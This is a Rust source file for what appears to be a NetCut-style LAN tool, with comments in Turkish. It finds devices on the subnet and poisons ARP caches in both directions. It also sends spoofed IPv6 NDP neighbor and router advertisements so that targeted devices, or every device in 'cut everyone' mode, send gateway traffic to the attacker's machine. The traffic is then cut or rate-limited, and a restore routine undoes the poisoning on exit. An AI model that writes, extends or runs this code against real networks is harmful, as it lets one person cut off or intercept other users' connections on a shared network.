use std::net::Ipv6Addr;
use std::sync::atomic::Ordering;
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::{Duration, Instant};

use pnet::datalink::{DataLinkReceiver, DataLinkSender};
use pnet::packet::arp::ArpOperations;
use pnet::packet::ethernet::{EtherTypes, EthernetPacket};
use pnet::packet::Packet;
use pnet::util::MacAddr;

use crate::net::NetworkInfo;
use crate::packet::{
    build_arp_spoof, build_ndp_na, build_ndp_ra, build_ndp_rs, is_link_local_v6,
    is_valid_host_ipv4, is_valid_unicast_mac, parse_arp, parse_ipv4_source, parse_ipv6_payload,
    parse_ns, parse_ra, ALL_NODES_MAC, ALL_NODES_V6, IPV6_PACKET_SIZE, PACKET_SIZE,
};
use crate::qos::QosGuard;
use crate::scan::{
    interruptible_sleep, scan_full_subnet, send_ipv6_echo, BG_SCAN_WAIT_MS, FOLLOWUP_SCAN_DELAY_MS,
    SCAN_INTERVAL_MS,
};
use crate::shared::{MutexExt, Shared};

pub const SPOOF_INTERVAL_MS: u64 = 1000;
pub const TX_PACING_US: u64 = 500;
/// 1 sn'lik dongude RA en fazla 3 sn'de bir gonderilir (RFC 4861 MIN_DELAY_BETWEEN_RAS).
const RA_INTERVAL_CYCLES: u64 = 3;
/// Hedefli modlarda eksik IPv6 adresleri icin echo sikligi (4 sn).
const DISCOVERY_ECHO_CYCLES: u64 = 4;
/// Herkes modunda yeni IPv6 cihazlari yavas tempoda kesfetmek icin echo sikligi (30 sn).
const BACKGROUND_ECHO_CYCLES: u64 = 30;
/// Gateway IPv6 adresi henuz bilinmiyorsa kac dongude bir RS gonderilecegi.
const RS_RETRY_CYCLES: u64 = 2;

/// Link-local olmayan tekil (global/ULA) IPv6 kaynak adresi mi?
fn is_routable_v6(addr: Ipv6Addr) -> bool {
    !addr.is_unspecified() && !addr.is_multicast() && !addr.is_loopback() && !is_link_local_v6(addr)
}

fn tx_send(tx: &Arc<Mutex<Box<dyn DataLinkSender>>>, packet: &[u8]) {
    let mut guard = tx.lock_ok();
    let _ = guard.send_to(packet, None);
}

fn handle_arp(
    eth: &EthernetPacket,
    shared: &Shared,
    net: &NetworkInfo,
    tx: &Arc<Mutex<Box<dyn DataLinkSender>>>,
    buf: &mut [u8],
) {
    let Some(info) = parse_arp(eth) else {
        return;
    };
    if !is_valid_host_ipv4(info.sender_ip) {
        return;
    }

    if info.operation == ArpOperations::Request {
        if info.target_ip == net.local_ip {
            // Kendi adresimiz icin gelen istege normal ARP cevabi.
            build_arp_spoof(
                buf,
                net.local_mac,
                info.sender_mac,
                net.local_mac,
                net.local_ip,
                info.sender_mac,
                info.sender_ip,
                ArpOperations::Reply,
            );
            if let Some(mut t) = tx.try_lock_ok() {
                let _ = t.send_to(buf, None);
            }
        } else if shared.is_attack_active()
            && info.target_ip == net.gateway_ip
            && info.sender_ip != net.local_ip
            && info.sender_ip != net.gateway_ip
            && net.in_subnet(info.sender_ip)
            && shared.is_mac_allowed(info.sender_mac)
        {
            // Yalnizca gateway hakkinda soran kapsam icindeki cihazlara anlik cevap.
            build_arp_spoof(
                buf,
                net.local_mac,
                info.sender_mac,
                net.local_mac,
                net.gateway_ip,
                info.sender_mac,
                info.sender_ip,
                ArpOperations::Reply,
            );
            if let Some(mut t) = tx.try_lock_ok() {
                let _ = t.send_to(buf, None);
                shared.instant_replies.fetch_add(1, Ordering::Relaxed);
                shared.spoof_packets.fetch_add(1, Ordering::Relaxed);
            }
        }
    }

    if info.sender_ip != net.gateway_ip
        && info.sender_ip != net.local_ip
        && net.in_subnet(info.sender_ip)
    {
        shared.record_v4(info.sender_ip, info.sender_mac);
    }
}

/// Pasif IPv4 kesfi: alt ag icindeki herhangi bir IPv4 paketinin kaynak
/// adresini ve Ethernet kaynak MAC'ini cihaz olarak kaydeder (mDNS, DHCP
/// yenileme, TCP/UDP trafigi vb.). Uyuyan telefonun ARP broadcast'ine
/// cevap vermedigi durumlarda dogal gozlem saglar.
fn handle_ipv4(eth: &EthernetPacket, shared: &Shared, net: &NetworkInfo) {
    let Some(src_ip) = parse_ipv4_source(eth.payload()) else {
        return;
    };
    let eth_src = eth.get_source();
    if !is_valid_host_ipv4(src_ip)
        || src_ip == net.local_ip
        || src_ip == net.gateway_ip
        || !net.in_subnet(src_ip)
        || eth_src == net.gateway_mac
    {
        return;
    }
    shared.record_v4(src_ip, eth_src);
}

fn handle_ipv6(
    eth: &EthernetPacket,
    eth_src: MacAddr,
    shared: &Shared,
    net: &NetworkInfo,
    tx: &Arc<Mutex<Box<dyn DataLinkSender>>>,
    buf: &mut [u8],
) {
    let Some(info) = parse_ipv6_payload(eth.payload()) else {
        return;
    };

    // Router Advertisement ile gateway'in link-local adresini asenkron ogren.
    if let Some(router) = parse_ra(&info) {
        if Some(router) != net.local_ipv6 && net.set_gateway_ipv6(router) {
            crate::dbg(&format!("IPv6 gateway öğrenildi: {}", router));
        }
    }

    // Pasif IPv6 kesfi: link-local ve global/ULA kaynakli paketlerden gonderen
    // cihazi kaydet. Global adresler QoS IPv6 filtreleri icin de gerekir.
    if (is_link_local_v6(info.src) || is_routable_v6(info.src)) && Some(info.src) != net.local_ipv6
    {
        let gateway_v6 = net.gateway_ipv6();
        if Some(info.src) != gateway_v6 && eth_src != net.gateway_mac && eth_src != net.local_mac {
            shared.record_v6(info.src, eth_src);
        }
    }

    // Gateway'in link-local adresi icin gelen NS'e solicited NA ile cevap ver.
    if let Some(target_v6) = parse_ns(&info) {
        if let Some(router_v6) = net.gateway_ipv6() {
            if target_v6 == router_v6
                && shared.is_attack_active()
                && eth_src != net.gateway_mac
                && shared.is_mac_allowed(eth_src)
            {
                let len = build_ndp_na(
                    buf,
                    net.local_mac,
                    eth_src,
                    router_v6,
                    info.src,
                    router_v6,
                    net.local_mac,
                    true,
                    true,
                );
                if let Some(mut t) = tx.try_lock_ok() {
                    let _ = t.send_to(&buf[..len], None);
                    shared.instant_replies.fetch_add(1, Ordering::Relaxed);
                    shared.spoof_packets.fetch_add(1, Ordering::Relaxed);
                }
            }
        }
    }
}

pub fn spawn_reader(
    mut rx: Box<dyn DataLinkReceiver>,
    shared: Arc<Shared>,
    net: Arc<NetworkInfo>,
    tx: Arc<Mutex<Box<dyn DataLinkSender>>>,
) -> thread::JoinHandle<()> {
    thread::spawn(move || {
        let mut arp_buf = [0u8; PACKET_SIZE];
        let mut v6_buf = [0u8; IPV6_PACKET_SIZE];

        while shared.is_running() {
            let packet = match rx.next() {
                Ok(p) => p,
                Err(_) => continue,
            };
            if !shared.is_running() {
                break;
            }
            let Some(eth) = EthernetPacket::new(packet) else {
                continue;
            };
            let eth_src = eth.get_source();
            if eth_src == net.local_mac || !is_valid_unicast_mac(eth_src) {
                continue;
            }
            match eth.get_ethertype() {
                EtherTypes::Arp => {
                    handle_arp(&eth, &shared, &net, &tx, &mut arp_buf);
                }
                EtherTypes::Ipv4 => handle_ipv4(&eth, &shared, &net),
                EtherTypes::Ipv6 if net.local_ipv6.is_some() => {
                    handle_ipv6(&eth, eth_src, &shared, &net, &tx, &mut v6_buf);
                }
                _ => {}
            }
        }

        shared.reader_alive.store(false, Ordering::SeqCst);
        crate::dbg("reader thread exited");
    })
}

pub fn spawn_spoof_sender(
    tx: Arc<Mutex<Box<dyn DataLinkSender>>>,
    shared: Arc<Shared>,
    net: Arc<NetworkInfo>,
    qos: Option<Arc<QosGuard>>,
) -> thread::JoinHandle<()> {
    thread::spawn(move || {
        let mut arp_buf = [0u8; PACKET_SIZE];
        let mut v6_buf = [0u8; IPV6_PACKET_SIZE];
        let cycle_dur = Duration::from_millis(SPOOF_INTERVAL_MS);
        let pacing = Duration::from_micros(TX_PACING_US);
        let mut cycle_no: u64 = 0;

        while shared.is_running() {
            // Yeni kesfedilen onceliksiz cihazlara spoof paketi gitmeden once
            // hiz siniri kurallarini ekle.
            if let Some(qos) = &qos {
                if let Err(e) = qos.sync(&shared) {
                    qos.warn_once(&e);
                }
            }

            let cycle_start = Instant::now();
            let single = shared.pinned_mode();
            let excluded = shared.excluded_mode();
            // "Herkesi kes" modunda IPv6 RA/NA katmana yayilir. Hedefli modlarda
            // yalnizca kesilecek cihazlara unicast NA gonderilir.
            let v6_broadcast = !single && !excluded;

            let targets_v4 = shared.snapshot_targets_v4(true);
            let mut sent: u64 = 0;

            for (target_ip, target_mac) in &targets_v4 {
                if !shared.is_running() {
                    break;
                }
                if !shared.is_mac_allowed(*target_mac) {
                    continue;
                }
                build_arp_spoof(
                    &mut arp_buf,
                    net.local_mac,
                    *target_mac,
                    net.local_mac,
                    net.gateway_ip,
                    *target_mac,
                    *target_ip,
                    ArpOperations::Reply,
                );
                tx_send(&tx, &arp_buf);
                sent += 1;
                thread::sleep(pacing);

                // Tek hedef modunda gateway'e zehir paketi gonderilmez.
                if !single {
                    build_arp_spoof(
                        &mut arp_buf,
                        net.local_mac,
                        net.gateway_mac,
                        net.local_mac,
                        *target_ip,
                        net.gateway_mac,
                        net.gateway_ip,
                        ArpOperations::Reply,
                    );
                    tx_send(&tx, &arp_buf);
                    sent += 1;
                    thread::sleep(pacing);
                }
            }
            shared.spoof_packets.fetch_add(sent, Ordering::Relaxed);

            // Gateway IPv6 link-local adresi henuz bilinmiyorsa periyodik RS gonder;
            // boylece IPv6 spoof/limit tum modlarda devreye girebilir.
            if let Some(src_v6) = net.local_ipv6 {
                if net.gateway_ipv6().is_none() && cycle_no.is_multiple_of(RS_RETRY_CYCLES) {
                    let len = build_ndp_rs(&mut v6_buf, net.local_mac, src_v6);
                    tx_send(&tx, &v6_buf[..len]);
                    thread::sleep(pacing);
                }
            }

            // IPv6 spoof/NDP tum modlarda etkin (bant onceliginde de).
            if net.local_ipv6.is_some() {
                if let Some(router_v6) = net.gateway_ipv6() {
                    let mut sent6: u64 = 0;
                    if v6_broadcast {
                        if cycle_no.is_multiple_of(RA_INTERVAL_CYCLES) {
                            let len = build_ndp_ra(&mut v6_buf, net.local_mac, router_v6, 1800);
                            tx_send(&tx, &v6_buf[..len]);
                            sent6 += 1;
                            thread::sleep(pacing);
                        }

                        let len = build_ndp_na(
                            &mut v6_buf,
                            net.local_mac,
                            ALL_NODES_MAC,
                            router_v6,
                            ALL_NODES_V6,
                            router_v6,
                            net.local_mac,
                            true,
                            false,
                        );
                        tx_send(&tx, &v6_buf[..len]);
                        sent6 += 1;
                        thread::sleep(pacing);

                        for (target_v6, _) in shared.snapshot_targets_v6(true) {
                            if !shared.is_running() {
                                break;
                            }
                            let len = build_ndp_na(
                                &mut v6_buf,
                                net.local_mac,
                                ALL_NODES_MAC,
                                target_v6,
                                ALL_NODES_V6,
                                target_v6,
                                net.local_mac,
                                false,
                                false,
                            );
                            tx_send(&tx, &v6_buf[..len]);
                            sent6 += 1;
                            thread::sleep(pacing);
                        }

                        if cycle_no.is_multiple_of(BACKGROUND_ECHO_CYCLES) {
                            send_ipv6_echo(&tx, &net, (cycle_no & 0xffff) as u16);
                            sent6 += 1;
                            thread::sleep(pacing);
                        }
                    } else {
                        let single = shared.pinned_mode();
                        for (victim_v6, victim_mac) in shared.snapshot_targets_v6(true) {
                            if !shared.is_running() {
                                break;
                            }
                            if !shared.is_mac_allowed(victim_mac) {
                                continue;
                            }
                            // Kurban: gateway link-local adresi artik saldirgan MAC'inde.
                            let len = build_ndp_na(
                                &mut v6_buf,
                                net.local_mac,
                                victim_mac,
                                router_v6,
                                victim_v6,
                                router_v6,
                                net.local_mac,
                                true,
                                false,
                            );
                            tx_send(&tx, &v6_buf[..len]);
                            sent6 += 1;
                            thread::sleep(pacing);

                            // Tek hedef modu haric gateway'e de kurban adresi
                            // saldirgan MAC'inde gibi bildirilir (iki yonlu kesme/limit).
                            if !single {
                                let len = build_ndp_na(
                                    &mut v6_buf,
                                    net.local_mac,
                                    net.gateway_mac,
                                    victim_v6,
                                    router_v6,
                                    victim_v6,
                                    net.local_mac,
                                    false,
                                    false,
                                );
                                tx_send(&tx, &v6_buf[..len]);
                                sent6 += 1;
                                thread::sleep(pacing);
                            }
                        }

                        if cycle_no.is_multiple_of(DISCOVERY_ECHO_CYCLES)
                            && shared.v6_discovery_needed()
                        {
                            send_ipv6_echo(&tx, &net, (cycle_no & 0xffff) as u16);
                            sent6 += 1;
                            thread::sleep(pacing);
                        }
                    }
                    shared.spoof_packets.fetch_add(sent6, Ordering::Relaxed);
                }
            }

            cycle_no = cycle_no.wrapping_add(1);
            let elapsed = cycle_start.elapsed();
            if elapsed < cycle_dur && !interruptible_sleep(&shared, cycle_dur - elapsed, None) {
                break;
            }
        }

        shared.sender_alive.store(false, Ordering::SeqCst);
        crate::dbg("sender thread exited");
    })
}

pub fn spawn_background_scanner(
    tx: Arc<Mutex<Box<dyn DataLinkSender>>>,
    shared: Arc<Shared>,
    net: Arc<NetworkInfo>,
) -> thread::JoinHandle<()> {
    thread::spawn(move || {
        let mut next_sweep = Instant::now() + Duration::from_millis(FOLLOWUP_SCAN_DELAY_MS);

        while shared.is_running() {
            if Instant::now() >= next_sweep {
                let stats = scan_full_subnet(
                    &tx,
                    &net,
                    &shared,
                    Duration::from_millis(BG_SCAN_WAIT_MS),
                    None,
                );
                shared.scan_cycles.fetch_add(1, Ordering::Relaxed);
                crate::dbg(&format!(
                    "bg scan: probed={} refreshed={} skipped={}",
                    stats.probed, stats.refreshed, stats.skipped
                ));
                next_sweep = Instant::now() + Duration::from_millis(SCAN_INTERVAL_MS);
                if !shared.is_running() {
                    break;
                }
            }

            let sleep_for = next_sweep.saturating_duration_since(Instant::now());
            if !interruptible_sleep(&shared, sleep_for, None) {
                break;
            }
        }

        shared.bg_alive.store(false, Ordering::SeqCst);
        crate::dbg("bg scanner thread exited");
    })
}

/// Cikista IPv4 ARP ve IPv6 NDP kayitlarini duzeltir. Bozuk kilitler kurtarilir.
pub fn restore_network(
    tx: &Arc<Mutex<Box<dyn DataLinkSender>>>,
    shared: &Arc<Shared>,
    net: &NetworkInfo,
) {
    let t_restore_start = Instant::now();
    crate::dbg("--- restore_network START ---");

    crate::say!("\n==================================================");
    crate::say!("🛑 UYGULAMA DURDURULUYOR");
    crate::say!("==================================================");
    crate::say!("🔧 ARP + NDP kayıtları geri yükleniyor...");

    let t = Instant::now();
    let targets_v4 = shared.snapshot_targets_v4(false);
    crate::dbg(&format!(
        "targets_v4 snapshot: {} cihaz, {:?}",
        targets_v4.len(),
        t.elapsed()
    ));

    let t = Instant::now();
    let targets_v6 = shared.snapshot_targets_v6(false);
    crate::dbg(&format!(
        "targets_v6 snapshot: {} cihaz, {:?}",
        targets_v6.len(),
        t.elapsed()
    ));

    let mut arp_buf = [0u8; PACKET_SIZE];
    let mut v6_buf = [0u8; IPV6_PACKET_SIZE];
    let pacing = Duration::from_micros(TX_PACING_US);
    let single = shared.pinned_mode();
    let v6_broadcast = !single && !shared.excluded_mode();

    let t_lock = Instant::now();
    let mut t = tx.lock_ok();
    crate::dbg(&format!("tx.lock() acquired in {:?}", t_lock.elapsed()));

    // --- IPv4 ARP restore ---
    let t_v4 = Instant::now();
    let mut v4_sent = 0u64;
    for (target_ip, target_mac) in &targets_v4 {
        // Hedefe: gateway yine gercek gateway MAC'inde.
        build_arp_spoof(
            &mut arp_buf,
            net.gateway_mac,
            *target_mac,
            net.gateway_mac,
            net.gateway_ip,
            *target_mac,
            *target_ip,
            ArpOperations::Reply,
        );
        for _ in 0..5 {
            let _ = t.send_to(&arp_buf, None);
            v4_sent += 1;
            thread::sleep(pacing);
        }

        if !single {
            // Gateway'e: hedef cihaz yine kendi MAC'inde.
            build_arp_spoof(
                &mut arp_buf,
                *target_mac,
                net.gateway_mac,
                *target_mac,
                *target_ip,
                net.gateway_mac,
                net.gateway_ip,
                ArpOperations::Reply,
            );
            for _ in 0..5 {
                let _ = t.send_to(&arp_buf, None);
                v4_sent += 1;
                thread::sleep(pacing);
            }
        }
    }
    crate::dbg(&format!(
        "IPv4 restore done: {} cihaz, {} paket, {:?}",
        targets_v4.len(),
        v4_sent,
        t_v4.elapsed()
    ));

    // --- IPv6 NDP restore ---
    let t_v6 = Instant::now();
    let mut v6_sent = 0u64;
    if net.local_ipv6.is_some() {
        if let Some(router_v6) = net.gateway_ipv6() {
            if v6_broadcast {
                // Spoof sirasinda gonderilen RA'nin SLLA'si da duzeltilmeli.
                let len = build_ndp_ra(&mut v6_buf, net.gateway_mac, router_v6, 1800);
                for _ in 0..3 {
                    let _ = t.send_to(&v6_buf[..len], None);
                    v6_sent += 1;
                    thread::sleep(pacing);
                }

                // Gateway NA'si targets_v6 bos olsa bile her zaman gonderilir.
                let len = build_ndp_na(
                    &mut v6_buf,
                    net.gateway_mac,
                    ALL_NODES_MAC,
                    router_v6,
                    ALL_NODES_V6,
                    router_v6,
                    net.gateway_mac,
                    true,
                    false,
                );
                for _ in 0..5 {
                    let _ = t.send_to(&v6_buf[..len], None);
                    v6_sent += 1;
                    thread::sleep(pacing);
                }

                // Her hedefin kendi link-local adresi kendi MAC'ine geri isaret etsin.
                for (target_v6, target_mac) in &targets_v6 {
                    let len = build_ndp_na(
                        &mut v6_buf,
                        *target_mac,
                        ALL_NODES_MAC,
                        *target_v6,
                        ALL_NODES_V6,
                        *target_v6,
                        *target_mac,
                        false,
                        false,
                    );
                    for _ in 0..3 {
                        let _ = t.send_to(&v6_buf[..len], None);
                        v6_sent += 1;
                        thread::sleep(pacing);
                    }
                }
            } else {
                // Hedefli modlarda yalnizca kesilen cihazlara unicast duzeltme NA'si.
                for (target_v6, target_mac) in &targets_v6 {
                    if !shared.is_mac_allowed(*target_mac) {
                        continue;
                    }
                    let len = build_ndp_na(
                        &mut v6_buf,
                        net.gateway_mac,
                        *target_mac,
                        router_v6,
                        *target_v6,
                        router_v6,
                        net.gateway_mac,
                        true,
                        false,
                    );
                    for _ in 0..5 {
                        let _ = t.send_to(&v6_buf[..len], None);
                        v6_sent += 1;
                        thread::sleep(pacing);
                    }
                    if !single {
                        // Gateway'deki bozuk kurban kaydi da geri alinir.
                        let len = build_ndp_na(
                            &mut v6_buf,
                            *target_mac,
                            net.gateway_mac,
                            *target_v6,
                            router_v6,
                            *target_v6,
                            *target_mac,
                            false,
                            false,
                        );
                        for _ in 0..5 {
                            let _ = t.send_to(&v6_buf[..len], None);
                            v6_sent += 1;
                            thread::sleep(pacing);
                        }
                    }
                }
            }
        }
    }
    crate::dbg(&format!(
        "IPv6 restore done: {} cihaz, {} paket, {:?}",
        targets_v6.len(),
        v6_sent,
        t_v6.elapsed()
    ));

    drop(t);
    crate::dbg("tx.lock() released");

    crate::say!(
        "✅ Kurtarma tamamlandı: {} IPv4, {} IPv6 cihaz",
        targets_v4.len(),
        targets_v6.len()
    );

    crate::dbg(&format!(
        "--- restore_network END, total {:?} ---",
        t_restore_start.elapsed()
    ));
}
